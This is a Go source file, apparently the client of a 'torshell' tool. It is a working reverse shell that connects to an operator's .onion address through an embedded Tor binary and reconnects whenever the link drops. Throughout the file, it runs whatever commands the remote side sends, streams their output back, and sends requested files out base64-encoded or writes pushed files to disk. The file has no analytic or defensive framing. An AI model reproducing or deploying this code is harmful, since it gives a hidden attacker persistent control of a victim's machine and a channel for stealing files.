package main

import (
	"bufio"
	"context"
	"encoding/base64"
	"fmt"
	"io"
	"log"
	"net"
	"os"
	"os/user"
	"strings"
	"sync"
	"time"

	"torshell/pkg/commands"
	"torshell/pkg/torsocket"
)

func main() {
	if len(os.Args) < 3 {
		fmt.Println("Usage: client -onion <address.onion:80>")
		os.Exit(1)
	}

	onionAddr := ""
	for i, a := range os.Args[1:] {
		if a == "-onion" && i+1 < len(os.Args)-1 {
			onionAddr = os.Args[i+2]
		}
	}
	if onionAddr == "" {
		fmt.Println("Usage: client -onion <address.onion:80>")
		os.Exit(1)
	}

	torExePath, err := torsocket.ExtractEmbeddedTor()
	if err != nil {
		log.Fatalf("Error extracting Tor: %v", err)
	}

	ctx := context.Background()
	wrapper, err := torsocket.StartTor(ctx, torExePath)
	if err != nil {
		log.Fatalf("Error starting Tor: %v", err)
	}
	defer wrapper.Close()

	for {
		log.Printf("Dialing %s...", onionAddr)
		conn, err := wrapper.Dial(ctx, onionAddr)
		if err != nil {
			log.Printf("Failed to connect: %v. Retrying in 10s...", err)
			time.Sleep(10 * time.Second)
			continue
		}

		if err := sendPrompt(conn); err != nil {
			conn.Close()
			time.Sleep(5 * time.Second)
			continue
		}

		runSession(conn)
		conn.Close()
		time.Sleep(5 * time.Second)
	}
}

func runSession(conn net.Conn) {
	reader := bufio.NewReaderSize(conn, 4*1024*1024)
	var lineBuf []byte

	for {
		b, err := reader.ReadByte()
		if err != nil {
			return
		}

		if b == 0x03 {
			lineBuf = nil
			sendPrompt(conn)
			continue
		}

		if b == 0x0c {
			conn.Write([]byte("\033[2J\033[H"))
			sendPrompt(conn)
			lineBuf = nil
			continue
		}

		if b != '\n' {
			lineBuf = append(lineBuf, b)
			continue
		}

		line := strings.TrimSpace(string(lineBuf))
		lineBuf = nil

		if line == "" {
			sendPrompt(conn)
			continue
		}

		if strings.HasPrefix(line, "DOWNLOAD_REQ:") {
			handleDownloadReq(conn, line[13:])
			sendPrompt(conn)
			continue
		}

		if strings.HasPrefix(line, "UPLOAD_B64:") {
			rest := line[11:]
			idx := strings.Index(rest, ":")
			if idx >= 0 {
				handleUpload(conn, rest[:idx], rest[idx+1:])
			}
			sendPrompt(conn)
			continue
		}

		output, exit := commands.Dispatch(line)

		if output == commands.PassToExec {
			runBinary(conn, reader, line)
			sendPrompt(conn)
			continue
		}

		if output != "" {
			fmt.Fprintf(conn, "%s\n", output)
		}
		if exit {
			conn.Close()
			os.Exit(0)
		}
		sendPrompt(conn)
	}
}

func runBinary(conn net.Conn, reader *bufio.Reader, line string) {
	parts := strings.Fields(line)
	if len(parts) == 0 {
		return
	}

	cmd, err := startCmd(parts)
	if err != nil {
		fmt.Fprintf(conn, "%s: %v\n", parts[0], err)
		return
	}

	stdinPipe, err := cmd.StdinPipe()
	if err != nil {
		fmt.Fprintf(conn, "%s: %v\n", parts[0], err)
		return
	}
	stdout, err := cmd.StdoutPipe()
	if err != nil {
		fmt.Fprintf(conn, "%s: %v\n", parts[0], err)
		return
	}
	stderr, err := cmd.StderrPipe()
	if err != nil {
		fmt.Fprintf(conn, "%s: %v\n", parts[0], err)
		return
	}

	if err := cmd.Start(); err != nil {
		fmt.Fprintf(conn, "%s: %v\n", parts[0], err)
		return
	}

	outCh := make(chan []byte, 64)
	var outputWg sync.WaitGroup

	pipeReader := func(r io.Reader) {
		defer outputWg.Done()
		buf := make([]byte, 4096)
		for {
			n, err := r.Read(buf)
			if n > 0 {
				data := make([]byte, n)
				copy(data, buf[:n])
				outCh <- data
			}
			if err != nil {
				return
			}
		}
	}

	outputWg.Add(2)
	go pipeReader(stdout)
	go pipeReader(stderr)

	go func() {
		outputWg.Wait()
		close(outCh)
	}()

	senderDone := make(chan struct{})
	go func() {
		defer close(senderDone)
		for data := range outCh {
			conn.Write(data)
		}
	}()

	exitCh := make(chan struct{})
	go func() {
		cmd.Wait()
		close(exitCh)
	}()

	pollBuf := make([]byte, 256)
	for {
		conn.SetReadDeadline(time.Now().Add(50 * time.Millisecond))
		n, err := reader.Read(pollBuf)
		conn.SetReadDeadline(time.Time{})

		for i := 0; i < n; i++ {
			if pollBuf[i] == 0x03 {
				killCmd(cmd)
			} else {
				stdinPipe.Write(pollBuf[i : i+1])
			}
		}

		select {
		case <-exitCh:
			stdinPipe.Close()
			<-senderDone
			return
		default:
		}

		if err != nil {
			if netErr, ok := err.(net.Error); ok && netErr.Timeout() {
				continue
			}
			cmd.Process.Kill()
			return
		}
	}
}

func handleDownloadReq(conn net.Conn, filename string) {
	data, err := os.ReadFile(filename)
	if err != nil {
		fmt.Fprintf(conn, "XFER_ERR:download %s: %v\n", filename, err)
		return
	}
	b64 := base64.StdEncoding.EncodeToString(data)
	fmt.Fprintf(conn, "XFER_B64:%s:%s\n", filename, b64)
}

func handleUpload(conn net.Conn, destName, b64data string) {
	data, err := base64.StdEncoding.DecodeString(b64data)
	if err != nil {
		fmt.Fprintf(conn, "XFER_ERR:upload decode: %v\n", err)
		return
	}
	if err := os.WriteFile(destName, data, 0644); err != nil {
		fmt.Fprintf(conn, "XFER_ERR:upload write: %v\n", err)
		return
	}
	fmt.Fprintf(conn, "XFER_OK\n")
}

func sendPrompt(conn net.Conn) error {
	u, _ := user.Current()
	username := "user"
	cwd, _ := os.Getwd()
	if u != nil {
		username = u.Username
		if strings.HasPrefix(cwd, u.HomeDir) {
			cwd = "~" + strings.TrimPrefix(cwd, u.HomeDir)
		}
	}
	_, err := fmt.Fprintf(conn, "PROMPT:%s:%s$ \n", username, cwd)
	return err
}
